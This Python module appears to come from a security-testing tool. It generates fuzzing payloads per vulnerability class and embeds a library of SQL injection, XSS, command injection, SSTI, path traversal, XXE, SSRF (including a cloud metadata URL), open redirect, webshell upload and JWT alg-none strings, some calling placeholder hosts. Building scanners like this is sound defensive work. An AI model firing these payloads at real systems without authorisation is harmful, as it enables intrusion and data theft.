"""Dynamic payload generation engine (self-built tool surface).

Instead of shipping one giant wordlist, the engine produces a bounded,
context-aware payload set per vulnerability class (SQLi, XSS, command
injection, SSTI, path traversal, XXE, SSRF, open redirect, upload, IDOR, JWT).
Encoding variants (url, unicode, upper) are generated on demand so fuzzing is
not limited to literal payloads.
"""

from __future__ import annotations

import hashlib
import json
import os
import time
import urllib.parse
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Literal

from pydantic import BaseModel, ConfigDict, Field, field_validator


PAYLOAD_SCHEMA_VERSION = "netsec.payload_generator/1"
PAYLOAD_LIBRARY_PATH = Path("configs/payload-library.json")
LEARNED_PAYLOAD_PATH = Path("runtime/state/payload-learned.json")
_payload_library_cache: tuple[dict[str, tuple[tuple[str, str], ...]], float] | None = None
PayloadClass = Literal[
    "sqli",
    "xss",
    "command_injection",
    "ssti",
    "path_traversal",
    "lfi",
    "xxe",
    "ssrf",
    "open_redirect",
    "file_upload",
    "idor",
    "jwt_none",
]
Encoding = Literal["none", "url", "upper", "unicode"]


class PayloadRequest(BaseModel):
    model_config = ConfigDict(extra="forbid")

    actor_id: str = Field(default="agent_worker", min_length=1, max_length=120)
    payload_class: PayloadClass
    limit: int = Field(default=20, ge=1, le=100)
    encoding: Encoding = "none"
    reason: str = Field(default="", max_length=1200)


def _validate_payload_value(value: str) -> str:
    """Candidate admission standard for learned payloads.

    Rejects empty/whitespace-only values, NUL and control characters, and
    degenerate repeats (e.g. 'aaaa...') that carry no probe signal."""
    text = str(value or "").strip()
    if not text:
        raise ValueError("payload value cannot be empty")
    if len(text) > 2000:
        raise ValueError("payload value exceeds 2000 characters")
    if any(ch in text for ch in ("\x00",)):
        raise ValueError("payload value contains NUL byte")
    if any(ord(ch) < 32 and ch not in ("\n", "\r", "\t") for ch in text):
        raise ValueError("payload value contains control characters")
    if len(text) >= 4 and len(set(text)) == 1:
        raise ValueError("payload value is a degenerate repeat")
    return text


class PayloadLearnRequest(BaseModel):
    model_config = ConfigDict(extra="forbid")

    payload_class: PayloadClass
    value: str = Field(min_length=1, max_length=2000)
    name: str = Field(default="", max_length=200)
    source: str = Field(default="operator", max_length=200)
    reason: str = Field(default="", max_length=1200)
    actor_id: str = Field(default="operator", min_length=1, max_length=120)

    @field_validator("value")
    @classmethod
    def _check_value(cls, value: str) -> str:
        return _validate_payload_value(value)


class PayloadResponse(BaseModel):
    model_config = ConfigDict(extra="forbid")

    schema_version: str = PAYLOAD_SCHEMA_VERSION
    payload_class: str
    encoding: str
    payloads: tuple[dict[str, str], ...] = Field(default_factory=tuple)
    count: int = 0


def _library_path() -> Path:
    override = os.environ.get("NETSEC_PAYLOAD_LIBRARY_PATH")
    return Path(override).expanduser() if override else PAYLOAD_LIBRARY_PATH


def _learned_payload_path() -> Path:
    override = os.environ.get("NETSEC_PAYLOAD_LEARNED_PATH")
    return Path(override).expanduser() if override else LEARNED_PAYLOAD_PATH


def _load_payload_library() -> dict[str, tuple[tuple[str, str], ...]]:
    """Load the reviewed per-class payload baseline from the data file."""
    global _payload_library_cache
    path = _library_path()
    now = time.time()
    if _payload_library_cache is not None:
        library, loaded_at = _payload_library_cache
        try:
            mtime = path.stat().st_mtime
        except OSError:
            mtime = 0.0
        if now - loaded_at < 60.0 and mtime <= loaded_at:
            return library
    try:
        payload = json.loads(path.read_text(encoding="utf-8"))
        classes = payload.get("classes") if isinstance(payload, dict) else None
        if isinstance(classes, dict):
            # A valid (possibly empty) data file is the authoritative baseline;
            # an empty file means an empty baseline, not "fall back to embedded".
            library: dict[str, tuple[tuple[str, str], ...]] = {}
            for cls, items in classes.items():
                rows = []
                for item in items if isinstance(items, list) else ():
                    if isinstance(item, dict) and str(item.get("value") or ""):
                        rows.append((str(item.get("name") or "p"), str(item["value"])))
                if rows:
                    library[str(cls)] = tuple(rows)
            _payload_library_cache = (library, time.time())
            return library
    except Exception:
        pass
    _payload_library_cache = (_LIBRARY, time.time())
    return _LIBRARY


def _read_learned_payloads() -> list[dict[str, Any]]:
    path = _learned_payload_path()
    if not path.is_file():
        return []
    try:
        payload = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return []
    return [item for item in (payload if isinstance(payload, list) else []) if isinstance(item, dict)]


def _write_learned_payloads(entries: list[dict[str, Any]]) -> None:
    path = _learned_payload_path()
    path.parent.mkdir(parents=True, exist_ok=True)
    temporary = path.with_suffix(f"{path.suffix}.tmp")
    temporary.write_text(json.dumps(entries, ensure_ascii=False, indent=2), encoding="utf-8")
    try:
        temporary.replace(path)
    except PermissionError:
        path.write_text(json.dumps(entries, ensure_ascii=False, indent=2), encoding="utf-8")


def _merge_into_payload_library(payload_class: str, entries: list[dict[str, Any]]) -> None:
    """Persist approved learned payloads into the reviewed baseline file."""
    path = _library_path()
    try:
        payload = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        payload = {"schema_version": "netsec.payload_library/1", "classes": {}}
    classes = payload.get("classes") if isinstance(payload, dict) else {}
    if not isinstance(classes, dict):
        classes = {}
    current = classes.get(payload_class, [])
    existing_values = {str(item.get("value") or "") for item in current if isinstance(item, dict)}
    for entry in entries:
        value = str(entry.get("value") or "")
        if not value or value in existing_values:
            continue
        current.append({"name": str(entry.get("name") or f"learned-{len(current)+1}"), "value": value})
        existing_values.add(value)
    classes[payload_class] = current
    payload["classes"] = classes
    path.parent.mkdir(parents=True, exist_ok=True)
    temporary = path.with_suffix(f"{path.suffix}.tmp")
    temporary.write_text(json.dumps(payload, ensure_ascii=False, indent=2), encoding="utf-8")
    try:
        temporary.replace(path)
    except PermissionError:
        path.write_text(json.dumps(payload, ensure_ascii=False, indent=2), encoding="utf-8")


def _learned_entry_id(payload_class: str, value: str) -> str:
    return f"learned-payload-{hashlib.sha256(f'{payload_class}:{value}'.encode()).hexdigest()[:16]}"


def generate_payloads(
    payload_class: str,
    *,
    limit: int = 20,
    encoding: str = "none",
) -> tuple[dict[str, str], ...]:
    """Return bounded named payloads for a vulnerability class with encoding.

    The reviewed baseline is merged with approved learned payloads so the
    system grows with actual use (admin approval persists into the library)."""

    raw = list(_load_payload_library().get(payload_class, ()))
    for entry in _read_learned_payloads():
        if str(entry.get("status") or "") != "approved":
            continue
        if str(entry.get("payload_class") or "") != payload_class:
            continue
        raw.append((str(entry.get("name") or "learned"), str(entry.get("value") or "")))
    result: list[dict[str, str]] = []
    for name, value in raw:
        encoded = _encode(value, encoding)
        result.append({"name": f"{name}:{encoding}", "value": encoded})
        if len(result) >= limit:
            break
    return tuple(result)


def _encode(value: str, encoding: str) -> str:
    if encoding == "url":
        return urllib.parse.quote(value, safe="")
    if encoding == "upper":
        return value.upper()
    if encoding == "unicode":
        return "".join(
            f"\\u{ord(ch):04x}" if ch not in "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789" else ch
            for ch in value
        )
    return value


_LIBRARY: dict[str, tuple[tuple[str, str], ...]] = {
    "sqli": (
        ("single-quote", "'"),
        ("boolean-true", "' OR '1'='1"),
        ("boolean-false", "' AND '1'='2"),
        ("union", "' UNION SELECT NULL--"),
        ("stacked", "'; DROP TABLE x--"),
        ("time", "' OR SLEEP(5)--"),
    ),
    "xss": (
        ("reflected", "<script>alert(1)</script>"),
        ("img-onerror", "<img src=x onerror=alert(1)>"),
        ("svg", "<svg/onload=alert(1)>"),
        ("event-handler", "\"><svg/onload=alert(1)>"),
    ),
    "command_injection": (
        ("semicolon", "; id"),
        ("pipe", "| id"),
        ("and", "&& id"),
        ("newline", "%0a id"),
        ("backtick", "`id`"),
        ("subshell", "$(id)"),
    ),
    "ssti": (
        ("basic", "{{7*7}}"),
        ("jinja", "{{config}}"),
        ("twig", "{{7*'7'}}"),
        ("freemarker", "${7*7}"),
    ),
    "path_traversal": (
        ("dotdot", "../../../../etc/passwd"),
        ("encoded", "%2e%2e%2f%2e%2e%2fetc%2fpasswd"),
        ("double-url", "..%252f..%252fetc%252fpasswd"),
        ("windows", "..\\..\\..\\windows\\win.ini"),
    ),
    "lfi": (
        ("php-filter", "php://filter/convert.base64-encode/resource=/etc/passwd"),
        ("data", "data://text/plain;base64,PD9waHAgZWNobyBwaHB1bmluZygpOz8+"),
    ),
    "xxe": (
        ("external-entity", '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>'),
        ("oob", '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "http://CALLBACK/">]><x>&e;</x>'),
    ),
    "ssrf": (
        ("localhost", "http://127.0.0.1"),
        ("metadata", "http://169.254.169.254/latest/meta-data/"),
        ("dns-oob", "http://CALLBACK/"),
        ("ipv6", "http://[::1]/"),
    ),
    "open_redirect": (
        ("absolute", "//evil.example"),
        ("protocol", "https://evil.example"),
        ("backslash", "/\\evil.example"),
        ("at-sign", "https://legit.example@evil.example/"),
    ),
    "file_upload": (
        ("php-double", "shell.php.jpg"),
        ("php-null", "shell.php%00.jpg"),
        ("php-case", "shell.PHP"),
        ("polyglot", "shell.php.png"),
    ),
    "idor": (
        ("zero", "0"),
        ("one", "1"),
        ("negative", "-1"),
        ("max-int", "2147483647"),
        ("uuid-zero", "00000000-0000-0000-0000-000000000000"),
    ),
    "jwt_none": (
        ("alg-none", '{"alg":"none","typ":"JWT"}'),
        ("alg-nonsense", '{"alg":"nonsense","typ":"JWT"}'),
    ),
}
